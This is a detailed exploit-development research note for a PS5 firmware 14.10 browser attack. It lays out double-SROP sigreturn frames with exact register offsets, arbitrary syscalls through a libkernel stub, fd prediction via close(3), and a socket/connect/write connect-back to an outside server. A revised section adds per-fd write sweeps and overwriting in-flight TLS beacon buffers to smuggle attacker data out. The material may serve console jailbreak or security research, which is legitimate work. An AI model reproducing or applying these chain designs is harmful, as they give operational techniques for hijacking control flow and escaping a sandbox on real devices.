# Angle C+E — Network side-channel via socket/connect/write

**Research only — no test execution.** Date 2026-12-01. Target: PS5 14.10, Zen 2, FreeBSD r230171.

---

## 0. Bottom line

1. **The rax→rdi problem is solvable without any gadget** by using the Q151 double-SROP
   (first sigreturn → `setcontext(jscRdi)` → second frame at `jscRdi` with *full*
   register control). We do not need to read `rax` at all if we make the fd
   deterministic: on FreeBSD, **`close(3)` forces `fd_freefile = 3`, so the next
   `socket()` returns fd 3**. That is the fd-control trick.
2. **A single `syscall` instruction can invoke arbitrary syscalls on PS5** — the
   public `elfldr` `pt_syscall()` sets arbitrary `rax` and single-steps through
   a `syscall; ret` at `libkernel NID HoLVWNanBBc + 0xa`. So `T389+0x08` should
   work for write(4)/socket(97)/connect(98) with arbitrary `rax`. The "kernel
   validates rax matches stub" constraint in the shared context should be
   treated as *unverified*; test it explicitly with the write probe.
3. If per-address NR validation *is* real, fall back to the **GOT-index search**
   (§4): dump GOT[i], cluster by address, brute-force candidate entries with a
   per-index marker string; the beacon log identifies the correct stub.
4. **Cheapest first probe** (highest confidence, one frame): keep a persistent
   WebSocket open from JS, then `write(fd, marker, len)` with fd guessed 3..40
   across reboots via `localStorage`. The server logs raw marker bytes.

---

## 1. ABI facts verified by research

### 1.1 FreeBSD syscall numbers (PS5 table matches FreeBSD 9 numbering)

| NR | name | args |
|----|------|------|
| 3 | read | fd, buf, nbyte |
| 4 | **write** | fd, buf, nbyte |
| 6 | **close** | fd |
| 27 | recvmsg | s, msg, flags |
| 28 | sendmsg | s, msg, flags |
| 97 | **socket** | domain, type, protocol |
| 98 | **connect** | s, name, namelen |
| 104 | bind | s, name, namelen |
| 105 | setsockopt | s, level, name, val, valsize |
| 133 | sendto | s, buf, len, flags, to, tolen |
| 135 | socketpair | domain, type, protocol, int *rsv |
| 417 | **sigreturn** | `struct sigcontext *sc` |

Sources: PS5SDK `include/sys/syscall.h`, psdevwiki Syscalls, FreeBSD `syscalls.master`,
garlicsaves PS5 syscall table, john-tornblom `syscall_map` (0x61=socket, 0x62=connect,
0x04=write at libkernel+0x31580/0x31860/0x328F0 on FW 2.00).

### 1.2 FreeBSD amd64 syscall ABI — **4th arg is R10, not RCX**

`syscall` clobbers RCX and R11. FreeBSD's `lib/libc/amd64/SYS.h` is explicit:

```
#define RSYSCALL(name) ENTRY(__sys_##name); ... ; mov $SYS_##name,%eax; KERNCALL; jb cerror; ret
#define KERNCALL movq %rcx, %r10; syscall
```

So each stub is **13 bytes**: `mov r10,rcx` (3) + `mov eax,NR` (5) + `syscall` (2) +
`jb cerror` (2) + `ret` (1). This matches the logbook's `syscall at T389+0x08`.
Correction to the logbook's Q8H note: there **is** a `mov r10,rcx` before the syscall.
For ≤3-arg syscalls (write, socket, connect, close) this is irrelevant, but **socketpair's
`rsv` pointer must be placed in R10**, not RCX.

Syscall arg registers: RDI, RSI, RDX, **R10**, R8, R9. Errors set CF and put positive
errno in RAX (libc stub branches to `cerror`).

### 1.3 Exact sigcontext/ucontext offsets (critical)

Cross-validated against GDB `amd64fbsd_sc_reg_offset` (24-byte prefix) **and** the
logbook's Q8E/Q137 measurements (`GO+0x18=mc_rdi`, `+0xB0=mc_rip`, `+0xC8=mc_rsp`,
`+0xA0=mc_flags`, `+0xD8=mc_len`, `+0xE0=mc_fpformat`). Offsets from the pointer in RDI:

| field | off | field | off |
|-------|-----|-------|-----|
| sc_onstack | 0x00 | sc_r8 | 0x38 |
| sc_mask (16B) | 0x08 | sc_r9 | 0x40 |
| **sc_rdi** | **0x18** | **sc_rax** | **0x48** |
| **sc_rsi** | **0x20** | sc_rbx | 0x50 |
| **sc_rdx** | **0x28** | sc_rbp | 0x58 |
| sc_rcx | 0x30 | sc_r10 | 0x60 |
| sc_r11 | 0x68 | sc_r12 | 0x70 |
| sc_r13 | 0x78 | sc_r14 | 0x80 |
| sc_r15 | 0x88 | trapno/fs/gs | 0x90 |
| sc_addr | 0x98 | **sc_flags** | **0xA0** |
| es/ds | 0xA4 | sc_err | 0xA8 |
| **sc_rip** | **0xB0** | **sc_cs** | **0xB8** |
| **sc_rflags** | **0xC0** | **sc_rsp** | **0xC8** |
| **sc_ss** | **0xD0** | mc_len | 0xD8 |
| mc_fpformat | 0xE0 | mc_ownedfp | 0xE8 |
| mc_fpstate[64] | 0xF0..0x2EF | **mc_fsbase** | **0x2F0** |
| mc_gsbase | 0x2F8 | | |

Validation values that survived JSC (Q137): `flags=0`, `cs=0x43`, `rflags=0x202`,
`ss=0x3B`, `len=0x320`, `fpformat=0x10000`. JSC overwrites 0x00–0x37 (7 slots) — so
**rdi/rsi/rdx/rcx are uncontrollable in the first frame but fully controllable in any
frame written at `jscRdi` or another heap address**.

**mc_fsbase is at +0x2F0.** Copy the original value from the ES ucontext into every
frame so that failed syscalls (`jb cerror`) do not fault on TLS access. This removes
the "syscall must succeed" constraint and turns EBADF into a benign link.

### 1.4 Sandbox status

- Upstream WebKit (changeset 295697, 2022) denies `SYS_socket` and `SYS_connect` in
  WebContent, but PS5's browser is a different process model. psdevwiki explicitly
  says "The System Internet Browser may be privileged in this sense but it must be
  confirmed by actual tests" and reports AF_ROUTE socket creation works in the
  browser on 13.60. Treat `socket()` as *probably allowed in browser, unproven*.
- Upstream 14.10 FINDINGS (Lua loader) confirm networking fully open: socket(97),
  connect(98), write(4), sendmsg(28), recvmsg(27), poll(209), socketpair(135 AF_UNIX),
  RAW sockets + IP_HDRINCL. The "blocked" results for mprotect/nanosleep were from
  the WebKit process and may be sandbox-specific — do **not** assume write is blocked.
- `sendto(133)` and `recvfrom(29)` crash the *Lua loader* when registered via
  `syscall.resolve()` — prefer `sendmsg`/`write` if testing from a payload context.
- **close(3) is safe even if fd 3 is already closed** (returns EBADF; with a valid
  fsbase, `cerror` returns normally).

---

## 2. Answer to question (2) — can SROP move rax into rdi?

**Yes, in two distinct ways.**

### 2.1 The Q151 double-SROP already gives full register control

```
frame A @ ES (only +0x38+ controllable):
    mc_rip  = T374            (setcontext)
    mc_rsp  = saP+0x200
    validation fields as Q137; leave +0x00..+0x37 (JSC overwrites them)
    -> sigreturn restores rdi = ES+0x18 = jscRdi (JSC's fixed CodeBlock pointer)
    -> setcontext(jscRdi)

frame B @ jscRdi (fully controlled — NOT touched by JSC):
    all of rdi/rsi/rdx/rcx/r8/r9/rax/rip/rsp set by us
```

The logbook's Q142 "double SROP is dead" conclusion was **superseded** by Q151: Q142
read the second frame from the *CallerFrame GC pointer*, whereas Q151 uses the actual
JSC-overwritten value at ES+0x18 (a fixed, writable CodeBlock address). Mitigation:
preserve bytes 0x00–0x17 of the CodeBlock when writing frame B.

### 2.2 Moving the *returned fd* into rdi without reading rax

We cannot execute `mov rdi, rax`, but we have two substitutes:

**(a) Predict the fd (preferred, §3).** `close(3)` → `socket()` returns 3. No rax read
needed; just write `mc_rdi = 3` in the connect/write frames.

**(b) `socketpair` output → next frame's mc_rdi.** `socketpair(AF_UNIX, SOCK_STREAM, 0,
rsv)` writes both fds into `rsv`. Set `rsv = A_next + 0x18` so the kernel overwrites the
*next frame's mc_rdi field* with fd0. Chain with the linker in §3.3. Caveat: FreeBSD's
`socketpair` is AF_UNIX-only (the 14.10 FINDINGS confirm AF_UNIX socketpair works);
the pair is local, so this is a **register-transfer primitive**, not a beacon by itself.
Still useful: it proves rax→rdi transfer without a gadget.

---

## 3. Concrete chain design

### 3.1 Variant A — minimal single-write probe (do this first)

Goal: prove `write(4)` is allowed from the WebKit process and find a live socket fd.

1. JS opens a WebSocket to `wss://10.99.99.78:443/wsprobe` (or a long-lived
   `fetch()` to a path the server keeps open). Keep it alive through the trigger.
2. Per boot, `localStorage.q_fd = N` cycles N = 3,4,5,…,40.
3. Q151 double-SROP, frame B at jscRdi:
   ```
   mc_rax   = 4                      ; SYS_write
   mc_rdi   = N                      ; guessed fd
   mc_rsi   = marker_ptr             ; "PS5W-NN\n" written at jscRdi+0x400
   mc_rdx   = 9                      ; len
   mc_rip   = T389 + 8               ; syscall; jb cerror; ret
   mc_rsp   = crash_stack            ; [0xDEAD0001]
   mc_fsbase= original from ES+0x2F0 ; survive EBADF -> cerror
   validation: cs=0x43, rflags=0x202, ss=0x3B, flags=0, len=0x320, fpformat=0x10000
   ```
   Frame A @ ES: `mc_rip = T374`, `mc_rsp = saP+0x200`, validation as Q137.
4. Dispatch `GOT[415]` (sigreturn) via `za.push(1)` with warmup push.
5. Oracle: server logs raw bytes `PS5W-NN` on the `/wsprobe` connection. Browser
   crash timing is irrelevant.

If no marker after all N, either write is sandbox-blocked, or the WS fd is outside
3..40, or `T389+8` really does validate rax. Distinguish with Variant B / §4.

### 3.2 Variant B — deterministic connect-back chain (the real goal)

**fd control trick (FreeBSD `fdalloc`/`fd_freefile`):**
`kern_close()` → `fdunused()` sets `fd_freefile = fd` when `fd < fd_freefile`.
`fdalloc(td, 0, &fd)` then starts scanning at `fd_freefile`. Therefore
`close(3)` makes the next `socket()` return **fd 3**, regardless of how many fds the
browser had open. (`socket()` calls `fdalloc(td, 0, …)`.) Even if fd 3 was already
free, `fd_freefile` is already 3, so the result is the same. Race window is a few
microseconds inside one chain — negligible.

**Frames (all at fixed writable heap addresses; pre-write before dispatch):**

| frame | addr | rax (NR) | rdi | rsi | rdx | r10 | rip |
|-------|------|----------|-----|-----|-----|-----|-----|
| A | ES | — | (JSC) | (JSC) | (JSC) | — | T374 |
| B | jscRdi | 6 close | 3 | — | — | — | T389+8 |
| C | jscRdi+0x800 | 97 socket | 2 AF_INET | 1 SOCK_STREAM | 0 | — | T389+8 |
| D | jscRdi+0x1000 | 98 connect | 3 | &sin | 16 | — | T389+8 |
| E | jscRdi+0x1800 | 4 write | 3 | &marker | 9 | — | T389+8 → crash |

`sockaddr_in` at `jscRdi+0x2000` (16 bytes):
`10 02 BB 01 0A 63 63 4E 00 00 00 00 00 00 00 00`
= `{sin_len=16, sin_family=2, sin_port=htons(443)=0xBB01, sin_addr=10.99.99.78}`
(first qword LE = `0x4E63630A01BB0210`, second = 0).
Marker at `jscRdi+0x2100` = `"PS5CB-Q151"` (10 bytes).

**Linker between frames** — needs a `pop rdi; ret` gadget (shared context says
`T389+0xB`). Fake stack link block at `saP+0x300 + i*0x40`:

```
[ pop_rdi_ret , addr_of_next_frame , T374 ]   ; as 3 consecutive qwords
```

Flow after each syscall's `ret`:
`ret → pop rdi; ret` → pops next-frame address into RDI → `ret` → `T374`
→ `setcontext(next_frame)` → next fully-controlled frame.

**Verify the gadget first.** Byte-layout analysis of FreeBSD's 13-byte stub suggests
`T389+0xB` is the displacement byte of `jb cerror`, not a real `pop rdi;ret`. So run a
one-frame test: set frame B's `mc_rip = T389+0xB`, put `[A_next, T374]` on the fake
stack, and pre-write frame C at `A_next` with `mc_rip = 0xDEAD0001`. A crash at
`0xDEAD0001` proves the gadget. If it fails, use fallback §3.4.

Frame E's fake stack is `[0xDEAD0001]` (terminal crash). Beacon fires on the TCP SYN
(D) and again on the write (E).

### 3.3 Linker variants (ordered by confidence)

1. **`pop rdi; ret` at T389+0xB** — fastest if confirmed.
2. **Raw `syscall; ret` directly**: if `T389+8` really is `syscall; jb; ret`, then
   `ret` after a successful syscall pops the next address. We still need rdi reloaded;
   combine with (1).
3. **`setcontext` as linker with `mc_rdi = frame_addr` and the real syscall arg in
   another register** — only works for syscalls taking a pointer in rdi (mprotect etc.),
   not for fd-based calls. Not useful here.
4. **No linker at all — Variant A with fd brute force.** Always available.

### 3.4 Fallback if no gadget and socket is blocked

Use Variant A on the JS-opened socket. Additionally try **`sendmsg` (28)** with
`msghdr` at a known address: `write` may be filtered while `sendmsg` is allowed
(upstream WebKit blocks socket/connect but not send/write on existing fds).

---

## 4. Exact GOT-index search procedure

Use this only if `T389+8` with arbitrary `rax` fails (per-address NR validation).

1. **Dump** `GOT[i]` for i = 0..2032 via `rdr(gBase + i*8, 8)` (data reads are safe).
   Beacon in batches: `Q:GA{start}={a0,a1,...}` (as Q149 Track A).
2. **Cluster** by address. Known libkernel clusters from the logbook:
   `[203-204], [291-292], [345-347], [374-389], [390-426]`. Known entries:
   `374=setcontext`, `389=close(NR6)`, `415=sigreturn(NR417)`, `416=_exit(NR1)`.
   Exclude those four plus any address outside the libkernel text range.
3. **Identify 13-byte stub runs**: sort candidate addresses; pairs whose delta is
   `0x0D` are consecutive `RSYSCALL` stubs (§1.2). A run of ≥4 such stubs is almost
   certainly a syscall-wrapper block. (Q149 Track A was designed for exactly this.)
4. **Brute-force with beacon markers.** For each candidate index `i`:
   - build a one-frame Q151 chain with `mc_rax = 4 (write)`, `mc_rdi = N` (start with
     an fd from Variant A that is known to be a live socket), `mc_rsi = marker`,
     `mc_rdx = len`, `mc_rip = GOT[i] + 8` (skip the `mov eax,NR` that would clobber
     our rax), `mc_rsp = crash`, `mc_fsbase = original`.
   - marker = `"GI{i:03d}\n"` so the server log directly names the winning index.
   - one candidate per boot via `localStorage.q_gi`; ~2 min/reboot.
   - **First hit identifies the write stub.** If no hit across all candidates, the
     validation theory holds and we must find the exact stub for each syscall.
5. **Find socket/connect stubs** by the same procedure:
   - socket candidate: frame with `rax=97, rdi=2, rsi=1, rdx=0`, then link to a
     known write stub with `rdi=3`; marker = `"SK{i}"`. But `close(3)` must be run
     first — use the known close stub (GOT[389], NR6) as frame B.
   - connect candidate: frame with `rax=98, rdi=3, rsi=&sin, rdx=16`, then link to
     write; the **TCP SYN to 10.99.99.78:443 is itself the oracle** (server logs the
     4-tuple), so even a blocked write still reports the connect index.
   - Alternative to connect: **`sendto(133)`** with `rdi=3, rsi=marker, rdx=len,
     r10=0 (flags), r8=&sin, r9=16` sends a UDP datagram that the server logs; one
     syscall after socket, no connect stub needed.
6. **Optional shortcut**: if a libkernel dump/offset table for 14.10 becomes
   available (the public `syscall_map` gives 2.00 offsets: write=0x31580,
   socket=0x31860, connect=0x328F0), map `GOT[i]` addresses to NRs by subtracting
   the libkernel base. This avoids brute force entirely.

---

## 5. Beacon verification method

Server side (`10.99.99.78`):

1. Run two listeners: the normal HTTP/S beacon logger on 443, plus a raw TCP
   capture that logs `(timestamp, src_ip, src_port, first_bytes_hex)` for every
   connection and every non-HTTP payload on the WS path.
2. Normal JS beacons are logged with their `FIRE` marker. The exploit marker
   (`PS5W-NN`, `GI{nnn}`, `PS5CB-Q151`) is a distinct ASCII string — grep for it.
3. **Timing correlation**: exploit fires ~immediately after the `FIRE` beacon;
   expect the raw event within the same 1–2 s window, before the ~2 s reboot beacon.
   Log the delta `t(raw) - t(FIRE)`; a value < 3 s is a true exploit event.
4. **Connect-only success**: even if write fails, a TCP SYN/SYN-ACK/ACK to
   `10.99.99.78:443` from `10.99.99.73` at the FIRE timestamp proves the
   `connect` syscall executed. This is the weakest-link oracle and should be
   instrumented first (simple Python `socket.accept()` or `tcpdump`).
5. **False positives**: the browser's own keepalive traffic to the same server
   can look similar. Tag the JS WebSocket with a unique path (`/wsprobe`) and
   require the raw marker bytes on *that* connection, or use a dedicated high port
   (e.g. 9999) for the exploit-only listener if a connect-back is preferred.
6. Per-boot `localStorage` state (`q_fd`, `q_gi`, `q_phase`) cycles guesses and is
   cleared by the `RESTART` handler; the server log is the ground truth, since
   browser crashes destroy JS state.

---

## 6. Risk register / open questions

| risk | mitigation |
|------|------------|
| `pop rdi;ret` at T389+0xB is actually `jb cerror` displacement | verify with §3.2 gadget test; fall back to Variant A |
| write(4) blocked by sandbox | try sendmsg(28) on same fd; try connect-only SYN oracle |
| socket(97) blocked in WebContent (upstream WebKit does block it) | Variant A is the fallback; psdevwiki says browser may be privileged — test |
| `T389+8` validates rax | §4 GOT search; elfldr evidence (arbitrary rax at a single syscall insn) argues against this |
| fd 3 races with another browser thread | window is microseconds; if flaky, retry with `close(3)` immediately before socket frame |
| cerror faults on TLS | set `mc_fsbase` from ES+0x2F0 in every frame |
| `close(3)` closes the JS beacon socket | irrelevant: we create a new socket for connect-back; for Variant A skip close entirely |
| jscRdi CodeBlock corruption before sigreturn | preserve bytes 0x00–0x17 as Q151 specifies |
| write budget (≤14–15 w6 per probe) | Variant A needs ~10 writes; Variant B needs ~50 — use the bulk TypedArray write primitive or split frame writes across two preparations |
| `connect` to 443 blocked by firewall on PC | server is already listening on 443 for beacons; no new rule needed |

---

## 7. Recommended execution order

1. **Gadget test** (one boot): confirm `T389+0xB` is `pop rdi; ret` (§3.2).
2. **Variant A, fd=3..20** (≈18 boots): proves write allowed + finds a live fd.
3. **Variant B** (one boot, after gadget confirmed): `close(3) → socket → connect(443)
   → write("PS5CB-Q151")`; verify TCP SYN + marker on server.
4. **§4 GOT search** only if steps 1–3 fail in a way that points to NR validation.

---

## 8. REVISION — socket(97) blocked; pivot to fd reuse (2026-12-01)

New state from operator: `socket(97)` is definitively MAC-blocked (zero TCP SYN in
pktmon). `getpid(20)` via `T389+8` confirms arbitrary NR works; `cerror` survives with
mapped fsbase; unlimited double-SROP chaining works; return-to-JS fails; a ~2 s
watchdog kills a sigreturn self-loop. The `socket → connect → write` chain above is
**dead**. Everything below supersedes §3.2/§4 for the network angle.

### 8.1 The decisive workflow: discover in JS, beacon it, THEN fire

We cannot read syscall results after the chain starts (no return to JS), but we
*can* read arbitrary memory and beacon it **before** the chain fires. So all
discovery happens in JS first; the SROP chain only *consumes* precomputed values.

### 8.2 Reusing an existing browser socket fd (Q1)

The kernel `struct filedesc` is not userland-readable, but the **fd integer is stored
in userland objects** and can be found:

1. **Scan for the peer address.** The HTTPS request to `10.99.99.78:443` leaves a
   binary `sockaddr_in` or packed IP near the request/handle object. Patterns:
   - binary `10 02 BB 01 0A 63 63 4E` = u64 `0x4E63630A01BB0210`
   - bare IPv4 `0x4E63630A` (10.99.99.78 as LE u32)
   - ASCII `"10.99.99.78"` in the URL string
   Scan the readable heap (`0x100000000`–`0x1000C00000`) with `rdr`, record every hit,
   then dump ±0x100 bytes around each hit and look for small positive integers
   (`1..100`) — those are fd candidates. **Beacon the candidate list before firing.**
2. **Follow the loader handle.** WebCore's `ResourceHandle` / libcurl `Curl_easy` →
   `connectdata` → `sockfd`, or Sony's `libSceNet` socket table in its `.data`
   (locate libSceNet base via a GOT entry). Same small-integer search.
3. **Syscall-based fd state read** (if needed, chained and consumed in-chain):
   - `getpeername(31, fd, buf, &len)` → writes peer sockaddr into a buffer we own
   - `getsockname(32, …)`, `fstat(189, fd, buf)` → `st_mode & S_IFSOCK` marks sockets
   - `fcntl(92, fd, F_GETFL, 0)` → confirms fd is open (EBADF otherwise)
   Because `cerror` now survives failures, we may call these on every candidate fd
   without risk. But since results can't reach JS, prefer (1)+(2) and beacon them.

**Practical answer: we do not even need to identify the exact fd.** Chain one
`write`/`sendmsg` per candidate fd (3..64), each with a **distinct marker** encoding
the fd number. The first marker that appears in packet capture identifies the live
socket fd and proves the write. This is robust and needs zero memory discovery.

### 8.3 sendmsg/sendto on an existing fd (Q2)

Yes — these do **not** create sockets, so the MAC policy on `socket(97)` does not
apply. Confirmed NRs/prototypes from `syscalls.master`:

- `28 sendmsg(int s, const struct msghdr *msg, int flags)` — 4th arg in **R10**
- `133 sendto(int s, buf, len, int flags, const sockaddr *to, socklen_t tolen)`
- `4 write(int fd, buf, len)` — simplest, 3 args
- `121 writev(int fd, const struct iovec *iov, u_int iovcnt)`

`struct msghdr` (SysV amd64): `msg_name(+0x00), msg_namelen(+0x08), msg_iov(+0x10),
msg_iovlen(+0x18), msg_control(+0x20), msg_controllen(+0x28), msg_flags(+0x30)`.
`struct iovec` = `{base, len}` (16 B). For a connected HTTPS socket set `msg_name=NULL`,
`msg_namelen=0`, `msg_iov=&marker_iov`, `msg_iovlen=1`, `flags=MSG_NOSIGNAL(0x20000) |
MSG_DONTWAIT(0x80)` (avoids SIGPIPE and blocking). All six arg registers including
R10 (sigcontext +0x60) and R9 (+0x? via ucontext) are controllable in a Q151 frame.
`write(4)` is preferred for the sweep; `sendmsg(28)` is the fallback if `write` is
filtered.

### 8.4 Raw bytes on a TLS socket are detectable (Q3)

`write()` injects bytes into the **kernel TCP send buffer**; the kernel does not
care that the userland TLS layer expects a valid record. Consequences:

- **Packet capture (pktmon/Wireshark on the PC) sees the raw bytes as TCP payload
  on the established connection.** A marker string or a distinctive payload length
  (e.g. 1337 or 4096 bytes) is unmistakable at the FIRE timestamp. This is the
  primary oracle and requires no TLS parsing.
- Server-side TLS stack sees an invalid record → emits `bad_record_mac` /
  `unexpected_message` alert or closes the connection. That alert/close at the FIRE
  timestamp is a second, independent observable event (log it from the Python SSL
  server or pktmon).
- Do **not** use the main beacon connection for this — use a second, dedicated
  connection opened just for the probe (`wss://10.99.99.78:443/wsprobe`), so a
  corrupted TLS stream does not kill the beacon channel we need for diagnostics.
- Keep the dedicated connection open with a hanging request (server holds the
  response) or a WebSocket; a completed `sendBeacon()` may already be closed.

### 8.5 pipe(42) / socketpair(135) (Q4)

They don't yield an external channel (both ends live in the same process), but they
are useful:

- **fd-allocation oracle.** `socketpair` writes two fds to `rsv`; `pipe` returns both
  packed in RAX. If we can get those values into JS we learn the current lowest free
  fd → bounds the brute-force range. Point `rsv` at a SROP frame's `mc_rdi` (+0x18)
  to auto-load one fd into the next frame without reading RAX.
- **Probe that fd creation in general is allowed.** If `socketpair(135)` succeeds
  while `socket(97)` fails, the MAC block is specifically on AF_INET socket creation —
  confirming that reuse is the only path.
- **AF_UNIX-only** on FreeBSD, so no direct path to the remote beacon. A local Unix
  service could theoretically be a relay, but that is speculative.

### 8.6 Hijacking in-flight browser data so a legitimate beacon carries the payload (Q5)

This is the cleanest signal because it stays inside valid TLS:

1. Immediately before firing, JS sends a **large beacon** (e.g. 1–4 MB body) with a
   known unique marker at a known offset, to the beacon server. The body lives in a
   JS-heap ArrayBuffer; the network stack copies it to the socket asynchronously.
2. `rdr`-scan the heap for the known body bytes → find the buffer address. **Beacon
   the address** before firing.
3. Overwrite the *tail* of that buffer (bytes not yet copied) with our payload marker.
   The network thread then transmits our bytes as part of a **valid TLS beacon** —
   the server logs a beacon whose body contains both the original marker and ours.
4. Variant: open a WebSocket, `send()` a large known frame, scan for its payload in
   the heap, overwrite the pending frame buffer; the WS thread emits a valid frame.
5. Variant: modify the beacon URL/query string of a still-queued `sendBeacon()`
   (`/beacon?tag=Q152` → `/beacon?tag=PWNED`) — requires the request not yet built.

This uses only arbitrary read/write, no syscalls at all, so MAC policy is irrelevant.
The race window is widened by body size. It also sidesteps the TLS-corruption issue
entirely.

### 8.7 Recommended execution order (revised)

1. **Heap scan + beacon** for peer-address patterns / fd candidates (§8.2) and for
   the large in-flight beacon buffer (§8.6). This costs no syscalls and no crash.
2. **Q5 in-flight buffer overwrite** — highest-value clean signal; if the server sees
   the modified beacon, done.
3. **§8.2 per-fd marker sweep** via Q151 chains (`write(4)` → `sendmsg(28)` fallback),
   observed by pktmon + TLS-error log. Distinct marker per fd.
4. **§8.5 socketpipe/pipe** only as an fd-range diagnostic.

Frame template for step 3 (per candidate fd N), identical to §3.1 but with
`mc_rax=4, mc_rdi=N, mc_rsi=marker_ptr, mc_rdx=len, mc_rip=T389+8`, linked by the
`pop rdi;ret → setcontext` chain, `mc_fsbase` copied from ES+0x2F0.

Sources consulted: LOGBOOK.md (Q8–Q151), PS5SDK syscall.h, FreeBSD `syscalls.master`,
`lib/libc/amd64/SYS.h`, GDB `amd64fbsd-tdep.c`, `nc` crate `ucontext.rs`, psdevwiki
Syscalls/Vulnerabilities, ZigZagBoi1 14.10 FINDINGS.md/RESEARCH_PAPER.md,
`elfldr` pt_syscall docs, `john-tornblom/PS5-UMTX-Jailbreak` syscall_map,
WebKit changeset 295697, AnyPS5 libSceNet/libkernel notes.
